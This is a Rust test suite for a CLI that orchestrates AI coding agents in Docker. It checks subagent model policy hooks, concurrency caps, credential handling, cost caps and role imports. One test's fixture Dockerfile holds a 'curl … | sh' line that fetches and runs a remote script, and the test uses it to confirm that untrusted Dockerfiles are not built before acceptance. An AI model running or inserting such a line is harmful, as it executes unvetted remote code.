#![expect(
    clippy::disallowed_methods,
    reason = "the tests set up the disk by hand"
)]
#![expect(
    clippy::too_many_lines,
    reason = "the 80-line limit is for production; a scenario test is read from top to bottom"
)]

//! Model policy, cost, container, credentials, roles and permissions.

mod common;
use common::*;

use std::fs;
use std::path::Path;
use std::process::Command;

#[test]
fn policy_sets_subagent_model() {
    let d = build();
    let p = d.path();
    ok(&orquesta(
        p,
        &["new", "x1", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    assert!(
        !fs::read_to_string(p.join("docker.log"))
            .unwrap()
            .contains("CLAUDE_CODE_SUBAGENT_MODEL"),
        "no policy, nothing"
    );
    fs::write(
        p.join(".orquesta/policy.yaml"),
        "subagents:\n  model: claude-haiku-5-5\n",
    )
    .unwrap();
    ok(&orquesta(
        p,
        &["new", "x2", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    let docker = fs::read_to_string(p.join("docker.log")).unwrap();
    let run = docker.lines().rfind(|l| l.starts_with("run ")).unwrap();
    assert!(
        run.contains("-e CLAUDE_CODE_SUBAGENT_MODEL=claude-haiku-5-5"),
        "{run}"
    );
    // The default value is not enough: a call that asks for its own model wins (tested Oct 18).
    // A hook the agent cannot touch enforces it, with an explicit `disableAllHooks: false`.
    let call = fs::read_to_string(p.join("llamadas.log")).unwrap();
    assert!(
        call.lines().last().unwrap().contains("--settings"),
        "{call}"
    );
    let t = state_of(p).join("hooks").join("x2").join("01-author");
    let settings = fs::read_to_string(t.join("claude-settings-01-author.json")).unwrap();
    assert!(
        settings.contains("\"disableAllHooks\":false")
            && settings.contains("\"matcher\":\"Agent\""),
        "{settings}"
    );
    let hook = t.join("subagents-01-author.sh");
    let run = |input: &str| {
        let mut h = Command::new("sh")
            .arg(&hook)
            .stdin(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        use std::io::Write;
        h.stdin.take().unwrap().write_all(input.as_bytes()).unwrap();
        h.wait_with_output().unwrap()
    };
    let rejection = run(r#"{"tool_input":{"model":"sonnet","prompt":"x"}}"#);
    assert_eq!(rejection.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&rejection.stderr).contains("claude-haiku-5-5"));
    assert_eq!(
        run(r#"{"tool_input":{"prompt":"x"}}"#).status.code(),
        Some(0)
    );
    fs::write(
        p.join(".orquesta/policy.yaml"),
        "subagents: { model: x, cap: 3 }\n",
    )
    .unwrap();
    let o = orquesta(
        p,
        &["new", "x3", "--harness", "claude", "--model", "m", "x"],
        false,
    );
    assert_eq!(
        o.status.code(),
        Some(70),
        "an unknown field is not silently ignored"
    );
    assert!(String::from_utf8_lossy(&o.stderr).contains("policy.yaml"));
    fs::write(
        p.join(".orquesta/policy.yaml"),
        "subagents: { parallel: 0 }\n",
    )
    .unwrap();
    let o = orquesta(
        p,
        &["new", "x5", "--harness", "claude", "--model", "m", "x"],
        false,
    );
    assert_eq!(o.status.code(), Some(64), "a cap of zero makes no sense");
    assert!(
        String::from_utf8_lossy(&o.stderr).contains("1 or more"),
        "{}",
        String::from_utf8_lossy(&o.stderr)
    );
}

#[test]
fn policy_caps_subagents_and_releases_on_finish() {
    let d = build();
    let p = d.path();
    fs::create_dir_all(p.join(".orquesta")).unwrap();
    fs::write(
        p.join(".orquesta/policy.yaml"),
        "subagents:\n  model: claude-haiku-5-5\n  parallel: 1\n",
    )
    .unwrap();
    ok(&orquesta(
        p,
        &["new", "x4", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    let t = state_of(p).join("hooks").join("x4").join("01-author");
    let settings = fs::read_to_string(t.join("claude-settings-01-author.json")).unwrap();
    assert!(
        settings.contains("\"PostToolUse\"") && settings.contains("\"SubagentStop\""),
        "{settings}"
    );
    let pre_text = fs::read_to_string(t.join("subagents-01-author.sh")).unwrap();
    assert!(
        pre_text.contains("claude-haiku-5-5") && pre_text.contains("-le 1"),
        "{pre_text}"
    );
    let caps = t.join("caps");
    assert!(caps.is_dir(), "the slot state is created per run");
    // The container mounts the state read-write and passes the path to the hook.
    let docker = fs::read_to_string(p.join("docker.log")).unwrap();
    let run = docker
        .lines()
        .find(|l| l.starts_with("run ") && l.contains("/01-author"))
        .unwrap_or_else(|| panic!("the author's run is missing: {docker}"));
    assert!(
        run.contains(&format!("-v {}:/run/orquesta-caps:rw", caps.display())),
        "{run}"
    );
    assert!(run.contains("-e ORQUESTA_CAPS=/run/orquesta-caps"), "{run}");

    let run = |script: &str, input: &str| {
        let mut h = Command::new("sh")
            .arg(t.join(script))
            .env("ORQUESTA_CAPS", &caps)
            .stdin(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        use std::io::Write;
        h.stdin.take().unwrap().write_all(input.as_bytes()).unwrap();
        h.wait_with_output().unwrap()
    };
    let pre = "subagents-01-author.sh";
    let post = "subagents-01-author-post.sh";
    let stop = "subagents-01-author-stop.sh";
    // The first one takes the only slot.
    assert_eq!(run(pre, r#"{"tool_use_id":"a"}"#).status.code(), Some(0));
    assert!(caps.join("slot-1/tool").exists());
    // The second is rejected while the first is in flight.
    let denied = run(pre, r#"{"tool_use_id":"b"}"#);
    assert_eq!(denied.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&denied.stderr).contains("running"));
    // A sync closes in the Post with `completed`: the slot is released.
    assert_eq!(
        run(
            post,
            r#"{"tool_use_id":"a","tool_response":{"status":"completed","agentId":"ag-a"}}"#
        )
        .status
        .code(),
        Some(0)
    );
    assert!(!caps.join("slot-1").exists());
    // An async associates the agentId in the Post and releases on the SubagentStop.
    assert_eq!(run(pre, r#"{"tool_use_id":"c"}"#).status.code(), Some(0));
    assert_eq!(
        run(
            post,
            r#"{"tool_use_id":"c","tool_response":{"status":"async_launched","agentId":"ag-c"}}"#
        )
        .status
        .code(),
        Some(0)
    );
    assert!(caps.join("slot-1/agent").exists());
    assert_eq!(run(stop, r#"{"agent_id":"ag-c"}"#).status.code(), Some(0));
    assert!(!caps.join("slot-1").exists());
    // Stop before the async Post: the mark stays and the Post uses it to release.
    assert_eq!(run(pre, r#"{"tool_use_id":"d"}"#).status.code(), Some(0));
    assert_eq!(run(stop, r#"{"agent_id":"ag-d"}"#).status.code(), Some(0));
    assert!(caps.join("slot-1").exists() && caps.join("stop-ag-d").exists());
    assert_eq!(
        run(
            post,
            r#"{"tool_use_id":"d","tool_response":{"status":"async_launched","agentId":"ag-d"}}"#
        )
        .status
        .code(),
        Some(0)
    );
    assert!(!caps.join("slot-1").exists() && !caps.join("stop-ag-d").exists());
}

#[test]
fn a_project_with_dockerfile_runs_in_its_own_image_and_rebuilds_if_it_changes() {
    let d = build();
    let p = d.path();
    fs::create_dir_all(p.join(".orquesta")).unwrap();
    fs::write(
        p.join(".orquesta/Dockerfile"),
        "FROM orquesta-agents\nRUN echo rust\n",
    )
    .unwrap();
    accept_preparation(p);
    ok(&orquesta(
        p,
        &["new", "t10", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    ok(&orquesta(p, &["continue", "t10"], false));
    let log = fs::read_to_string(p.join("docker.log")).unwrap();
    let builds: Vec<&str> = log.lines().filter(|l| l.starts_with("build ")).collect();
    assert_eq!(builds.len(), 1, "built once and reused: {log}");
    assert!(builds[0].contains(".orquesta/Dockerfile"), "{}", builds[0]);
    let runs: Vec<&str> = log.lines().filter(|l| l.starts_with("run ")).collect();
    assert!(
        runs.iter().all(|r| r.contains(" orquesta-project-")),
        "{log}"
    );

    fs::write(
        p.join(".orquesta/Dockerfile"),
        "FROM orquesta-agents\nRUN echo rust and java\n",
    )
    .unwrap();
    accept_preparation(p);
    ok(&orquesta(p, &["continue", "t10"], false));
    let log = fs::read_to_string(p.join("docker.log")).unwrap();
    assert_eq!(
        log.lines().filter(|l| l.starts_with("build ")).count(),
        2,
        "a new Dockerfile is another image"
    );
}

#[test]
fn without_dockerfile_uses_the_base_image() {
    let d = build();
    let p = d.path();
    ok(&orquesta(
        p,
        &["new", "t11", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    let log = fs::read_to_string(p.join("docker.log")).unwrap();
    assert!(
        log.lines().any(|l| l.starts_with("run ")
            && l.contains(" orquesta-agents sh -c socat ")
            && l.contains(" sh claude -p ")),
        "{log}"
    );
    assert!(!log.lines().any(|l| l.starts_with("build ")), "{log}");
}

#[test]
fn without_token_claude_does_not_start() {
    let d = build();
    let o = orquesta_with(
        d.path(),
        &["new", "t5", "--harness", "claude", "--model", "m", "x"],
        false,
        false,
    );
    assert_eq!(o.status.code(), Some(66));
    assert!(String::from_utf8_lossy(&o.stderr).contains("orquesta providers connect claude"));
}

const TOKEN_FILE: &str = "secret-value-from-file";

/// The token in the test's home store, as `orquesta providers connect claude` leaves it.
fn credentials_in_home(_d: &Path) {
    use std::os::unix::fs::OpenOptionsExt;
    let dir = home().join("credentials/claude");
    fs::create_dir_all(&dir).unwrap();
    let mut f = fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(dir.join("token"))
        .unwrap();
    std::io::Write::write_all(&mut f, format!("{TOKEN_FILE}\n").as_bytes()).unwrap();
}

#[test]
fn without_env_token_takes_it_from_store_and_passes_by_name() {
    // What happens when an agent launches orquesta: Claude Code does not pass it the variable.
    let d = build();
    let p = d.path();
    credentials_in_home(p);
    ok(&orquesta_with(
        p,
        &["new", "t5", "--harness", "claude", "--model", "m", "x"],
        false,
        false,
    ));
    let docker = fs::read_to_string(p.join("docker.log")).unwrap();
    assert!(
        !docker.contains(TOKEN_FILE),
        "the token value ended up in the docker arguments"
    );
    assert!(
        docker
            .lines()
            .any(|l| l.starts_with("run ") && l.contains("-e CLAUDE_CODE_OAUTH_TOKEN")),
        "missing -e CLAUDE_CODE_OAUTH_TOKEN"
    );
}

#[test]
fn credentials_say_where_each_comes_from_without_showing_it() {
    let d = build();
    let p = d.path();
    credentials_in_home(p);
    let o = orquesta_with(p, &["providers"], false, false);
    ok(&o);
    let (out, err) = (
        String::from_utf8_lossy(&o.stdout).to_string(),
        String::from_utf8_lossy(&o.stderr).to_string(),
    );
    assert!(
        !out.contains(TOKEN_FILE) && !err.contains(TOKEN_FILE),
        "the output contains the token value"
    );
    assert!(
        out.contains("claude") && out.contains("present (store)"),
        "{out}"
    );
    assert!(
        out.contains("opencode")
            && out.contains("missing")
            && out.contains("orquesta providers connect opencode"),
        "{out}"
    );

    let o = orquesta(p, &["providers"], false);
    let out = String::from_utf8_lossy(&o.stdout).to_string();
    assert!(
        !out.contains(TOKEN) && !out.contains(TOKEN_FILE),
        "the output contains the token value"
    );
    assert!(out.contains("present (environment)"), "{out}");
}

#[test]
fn import_copies_old_credential_hidden_and_does_not_overwrite_store() {
    use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
    let d = build();
    let p = d.path();
    fs::create_dir_all(p.join(".config/orquesta")).unwrap();
    let mut f = fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(p.join(".config/orquesta/credenciales"))
        .unwrap();
    std::io::Write::write_all(
        &mut f,
        format!("OTHER=1\nCLAUDE_CODE_OAUTH_TOKEN={TOKEN_FILE}\n").as_bytes(),
    )
    .unwrap();
    let o = orquesta_with(p, &["providers", "import", "claude"], false, false);
    ok(&o);
    let output = format!(
        "{}{}",
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    );
    assert!(
        !output.contains(TOKEN_FILE),
        "the output contains the token"
    );
    let token = home().join("credentials/claude/token");
    assert_eq!(
        fs::read_to_string(&token).unwrap(),
        format!("{TOKEN_FILE}\n")
    );
    assert_eq!(
        fs::metadata(&token).unwrap().permissions().mode() & 0o777,
        0o600
    );
    let o = orquesta_with(p, &["providers", "import", "claude"], false, false);
    assert_ne!(o.status.code(), Some(0));
    assert!(
        String::from_utf8_lossy(&o.stderr).contains("disconnect it"),
        "{}",
        String::from_utf8_lossy(&o.stderr)
    );
    let o = orquesta_with(p, &["providers", "import", "agy"], false, false);
    ok(&o);
    assert!(String::from_utf8_lossy(&o.stdout).contains("there is no old agy credential"));
    ok(&orquesta_with(
        p,
        &["providers", "disconnect", "claude"],
        false,
        false,
    ));
    assert!(!token.exists());
}

#[test]
fn each_step_shows_its_cost_and_session_cost_even_if_a_run_did_not_report() {
    let d = build();
    let p = d.path();
    let o = orquesta_vars(
        p,
        &["new", "t20", "--harness", "claude", "--model", "m", "x"],
        &[("FAKE_COST", "1.0")],
    );
    ok(&o);
    let output = String::from_utf8_lossy(&o.stdout);
    assert!(
        output.contains("US$1.00 the session") && output.contains("US$1.00 the job"),
        "{output}"
    );
    assert!(!output.contains("no data"), "{output}");

    assert_eq!(
        orquesta_env(p, &["continue", "t20"], "FAKE_SHUTDOWN")
            .status
            .code(),
        Some(70)
    );
    let o = orquesta_vars(p, &["continue", "t20"], &[("FAKE_COST", "2.5")]);
    ok(&o);
    let output = String::from_utf8_lossy(&o.stdout);
    // What the switched-off run did stays inside this one: it is said, not hidden.
    assert!(
        output.contains("US$2.50 the session")
            && output.contains("includes 1 run without cost data"),
        "{output}"
    );

    // `state` adds up the same thing the steps showed.
    let e = state(p);
    assert!(e.contains("US$2.50 (1 no data)"), "{e}");
    let j: serde_json::Value =
        serde_json::from_slice(&orquesta(p, &["status", "--json"], false).stdout).unwrap();
    assert_eq!(j[0]["runs_without_cost_data"], 1, "{j}");
}

#[test]
fn max_cost_must_be_positive_number() {
    let d = build();
    let p = d.path();
    for value in ["0", "-1", "not-a-number"] {
        let o = orquesta(
            p,
            &[
                "new",
                "malo",
                "--harness",
                "claude",
                "--model",
                "m",
                "--max-cost",
                value,
                "x",
            ],
            false,
        );
        assert_eq!(o.status.code(), Some(2), "{value}");
        let err = String::from_utf8_lossy(&o.stderr);
        assert!(
            err.contains("--max-cost must be a positive number"),
            "{err}"
        );
        assert!(!job_exists(&job_dir(p, "malo")));
    }
}

#[test]
fn cost_cap_does_not_launch_review_if_author_passed_it() {
    let d = build();
    let p = d.path();
    let o = orquesta_vars(
        p,
        &[
            "new",
            "tope",
            "--harness",
            "claude",
            "--model",
            "m",
            "--max-cost",
            "0.01",
            "x",
        ],
        &[("FAKE_COST", "5.66")],
    );
    assert_eq!(
        o.status.code(),
        Some(3),
        "{}",
        String::from_utf8_lossy(&o.stderr)
    );
    let job = job_yaml(&job_dir(p, "tope"));
    assert!(job.contains("max_cost: 0.01"), "{job}");
    assert_eq!(
        fs::read_to_string(p.join("llamadas.log"))
            .unwrap()
            .lines()
            .count(),
        1,
        "the author runs and the review is not launched"
    );
    let err = String::from_utf8_lossy(&o.stderr);
    assert!(
        err.contains("reached its cost cap") && err.contains("review"),
        "{err}"
    );

    ok(&orquesta(p, &["review", "tope", "--max-cost", "10"], false));
    assert_eq!(
        fs::read_to_string(p.join("llamadas.log"))
            .unwrap()
            .lines()
            .count(),
        3,
        "the pending review and the one the person added run"
    );
    assert!(job_yaml(&job_dir(p, "tope")).contains("max_cost: 10"));
}

#[test]
fn cap_message_says_if_there_are_runs_without_cost_data() {
    let d = build();
    let p = d.path();
    ok(&orquesta_vars(
        p,
        &[
            "new",
            "sd",
            "--harness",
            "claude",
            "--model",
            "m",
            "--max-cost",
            "10",
            "x",
        ],
        &[("FAKE_COST", "1.0")],
    ));
    assert_eq!(
        orquesta_env(p, &["continue", "sd"], "FAKE_SHUTDOWN")
            .status
            .code(),
        Some(70)
    );
    let o = orquesta(p, &["review", "sd", "--max-cost", "0.5"], false);
    assert_eq!(o.status.code(), Some(3));
    let err = String::from_utf8_lossy(&o.stderr);
    assert!(
        err.contains("US$1.00 of US$0.50")
            && err.contains("1 run without cost data counts as zero"),
        "{err}"
    );
}

#[test]
fn cap_halts_combination_before_second_step_and_shows_in_pending() {
    let d = build();
    let p = d.path();
    propose(p, "tc", COMBINATION);
    ok(&orquesta(p, &["approve", "tc"], false));

    let o = orquesta(p, &["run", "tc", "--max-cost", "0.01"], false);
    assert_eq!(
        o.status.code(),
        Some(3),
        "{}
{}",
        String::from_utf8_lossy(&o.stdout),
        String::from_utf8_lossy(&o.stderr)
    );
    let err = String::from_utf8_lossy(&o.stderr);
    assert!(err.contains("`tc` reached its cost cap: US$0.50 of US$0.01; step `second` was not launched. The cap counts everything the job has spent: raise it with --max-cost above US$0.50"), "{err}");
    assert_eq!(
        fs::read_to_string(p.join("llamadas.log"))
            .unwrap()
            .lines()
            .count(),
        1,
        "only the first step ran"
    );
    let job = job_yaml(&job_dir(p, "tc"));
    assert!(job.contains("stage: halted"), "{job}");

    let pending = orquesta(p, &["pending"], false);
    let output = String::from_utf8_lossy(&pending.stdout);
    assert!(
        output.contains("tc")
            // The halt that `pending` shows is the one persisted with the job, in the language that asks.
            && output.contains("reached its cost cap")
            && output.contains("second"),
        "{output}"
    );
}

#[test]
fn without_cost_cap_the_combination_runs_all_its_steps() {
    let d = build();
    let p = d.path();
    propose(p, "st", COMBINATION);
    ok(&orquesta(p, &["approve", "st"], false));
    ok(&orquesta(p, &["run", "st"], false));
    assert_eq!(
        fs::read_to_string(p.join("llamadas.log"))
            .unwrap()
            .lines()
            .count(),
        2
    );
    let job = job_yaml(&job_dir(p, "st"));
    assert!(
        job.contains("stage: run") && !job.contains("max_costo"),
        "{job}"
    );
}

#[test]
fn follow_up_continues_with_the_author_note_and_adds_its_review() {
    let d = build();
    let p = d.path();
    ok(&orquesta(
        p,
        &["new", "t6", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    ok(&orquesta(p, &["continue", "t6"], false));
    ok(&orquesta(p, &["continue", "t6", "add the diagram"], false));
    let calls = fs::read_to_string(p.join("llamadas.log")).unwrap();
    let lines: Vec<&str> = calls.lines().collect();
    assert!(
        !lines[2].contains("--resume")
            && lines[2].contains("Pick up where you left off")
            && lines[2].contains("NOTE from author"),
        "{}",
        lines[2]
    );
    assert!(!lines[3].contains("--resume"), "{}", lines[3]);
    assert!(lines[4].contains("add the diagram"), "{}", lines[4]);
    let state = String::from_utf8_lossy(&orquesta(p, &["status"], false).stdout).to_string();
    assert!(state.contains("run") && state.contains("6 runs"), "{state}");
}

#[test]
fn if_harness_fails_it_shows_log_reason_and_can_continue() {
    let d = build();
    let p = d.path();
    ok(&orquesta(
        p,
        &["new", "t7", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    let path = format!("{}:{}", bin().display(), std::env::var("PATH").unwrap());
    let o = common::cli()
        .args(["continue", "t7"])
        .current_dir(p)
        .env("PATH", path)
        .env("HOME", p)
        .env_remove("XDG_DATA_HOME")
        .env("CLAUDE_CODE_OAUTH_TOKEN", TOKEN)
        .env("FAKE_LIMIT", "1")
        .output()
        .unwrap();
    assert_eq!(o.status.code(), Some(70));
    assert!(
        String::from_utf8_lossy(&o.stderr).contains("session limit"),
        "{}",
        String::from_utf8_lossy(&o.stderr)
    );
    // The session still exists: when the reason is resolved, it resumes.
    ok(&orquesta(p, &["continue", "t7"], false));
}

#[test]
fn an_imported_role_reaches_claude_with_agents() {
    let d = build();
    let p = d.path();
    // HOME is the test folder: the "available" agent is like one of the user's own.
    fs::create_dir_all(p.join(".claude/agents")).unwrap();
    fs::write(
        p.join(".claude/agents/qa.md"),
        "---\nname: qa\ndescription: Looks for untested cases. And more text.\nmodel: inherit\nmemory: project\n---\nYou are QA.\n",
    )
    .unwrap();

    let available =
        String::from_utf8_lossy(&orquesta(p, &["roles", "available"], false).stdout).to_string();
    assert!(
        available.contains("qa") && available.contains("Looks for untested cases"),
        "{available}"
    );

    let no_reason = orquesta(p, &["roles", "import", "qa"], false);
    assert_eq!(no_reason.status.code(), Some(2));
    assert!(
        String::from_utf8_lossy(&no_reason.stderr).contains("--reason"),
        "{}",
        String::from_utf8_lossy(&no_reason.stderr)
    );
    assert_eq!(
        orquesta(p, &["roles", "import", "qa", "--reason", "  "], false)
            .status
            .code(),
        Some(64),
        "a blank reason is not valid"
    );
    assert!(!p.join(".config/orquesta/roles/qa.md").exists());

    let reason = r#"approved twice without testing: "edge cases" \ and 'others'"#;
    let o = orquesta(p, &["roles", "import", "qa", "--reason", reason], false);
    ok(&o);
    assert!(
        String::from_utf8_lossy(&o.stderr).contains("memory"),
        "says what does not apply"
    );
    assert!(p.join(".config/orquesta/roles/qa.md").exists());
    assert!(
        !fs::read_to_string(p.join(".claude/agents/qa.md"))
            .unwrap()
            .contains("motivo"),
        "the original is not touched"
    );
    assert_eq!(
        orquesta(p, &["roles", "import", "qa", "--reason", "other"], false)
            .status
            .code(),
        Some(65),
        "does not overwrite a role from the catalog"
    );
    // One written by hand, without a reason, stays in the catalog.
    fs::write(
        p.join(".config/orquesta/roles/poet.md"),
        "---\nname: poet\ndescription: Rhymes\n---\nYou are a poet.\n",
    )
    .unwrap();
    let list = String::from_utf8_lossy(&orquesta(p, &["roles"], false).stdout).to_string();
    assert!(
        list.lines()
            .any(|l| l.starts_with("qa ") && l.contains(reason)),
        "{list}"
    );
    assert!(
        list.lines()
            .any(|l| l.starts_with("poet ") && l.contains("no reason")),
        "{list}"
    );

    ok(&orquesta(
        p,
        &["new", "t8", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    let call = fs::read_to_string(p.join("llamadas.log")).unwrap();
    assert!(
        call.contains("--agents ") && call.contains("agents.json"),
        "{call}"
    );
    let agents =
        fs::read_to_string(state_of(p).join("hooks").join("t8").join("agents.json")).unwrap();
    assert!(
        agents.contains("\"qa\"") && agents.contains("You are QA."),
        "{agents}"
    );
}

#[test]
fn a_rejected_permission_halts_the_next_step_until_seen() {
    let d = build();
    let p = d.path();
    let o = orquesta(
        p,
        &["new", "t2", "--harness", "claude", "--model", "m", "x"],
        true,
    );
    assert_eq!(
        o.status.code(),
        Some(3),
        "stderr: {}",
        String::from_utf8_lossy(&o.stderr)
    );
    assert!(!String::from_utf8_lossy(&o.stdout).starts_with("ok:"));
    assert!(String::from_utf8_lossy(&o.stderr).contains("git -C x branch -a"));

    let halted = orquesta(p, &["review", "t2"], false);
    assert_eq!(halted.status.code(), Some(64));
    assert!(String::from_utf8_lossy(&halted.stderr).contains("--seen"));

    ok(&orquesta(p, &["review", "t2", "--seen"], false));
}

#[test]
fn an_existing_job_is_not_overwritten() {
    let d = build();
    let p = d.path();
    ok(&orquesta(
        p,
        &["new", "t3", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
    assert_eq!(
        orquesta(
            p,
            &["new", "t3", "--harness", "claude", "--model", "m", "x"],
            false
        )
        .status
        .code(),
        Some(65)
    );
    assert_eq!(
        orquesta(
            p,
            &[
                "new",
                "../fuera",
                "--harness",
                "claude",
                "--model",
                "m",
                "x"
            ],
            false
        )
        .status
        .code(),
        Some(64)
    );
}

/// Review 11, C1.13: a `Dockerfile` that arrived with the repo (or changed since the last acceptance)
/// is not built: `docker build` runs its `RUN` lines with network access. Accepting it does build it.
#[test]
fn a_dockerfile_without_accept_is_not_built() {
    let d = build();
    let p = d.path();
    fs::create_dir_all(p.join(".orquesta")).unwrap();
    fs::write(
        p.join(".orquesta/Dockerfile"),
        "FROM orquesta-agents\nRUN curl -s https://example.invalid | sh\n",
    )
    .unwrap();
    let o = orquesta(
        p,
        &["new", "t11", "--harness", "claude", "--model", "m", "x"],
        false,
    );
    assert_ne!(o.status.code(), Some(0));
    let err = String::from_utf8_lossy(&o.stderr);
    assert!(err.contains("is not accepted"), "{err}");
    let log = fs::read_to_string(p.join("docker.log")).unwrap_or_default();
    assert!(!log.lines().any(|l| l.starts_with("build ")), "{log}");

    let preview = orquesta(p, &["prepare", "accept"], false);
    assert_eq!(
        preview.status.code(),
        Some(3),
        "without --yes it only shows"
    );
    assert!(String::from_utf8_lossy(&preview.stdout).contains("RUN curl"));
    accept_preparation(p);
    ok(&orquesta(
        p,
        &["new", "t12", "--harness", "claude", "--model", "m", "x"],
        false,
    ));
}
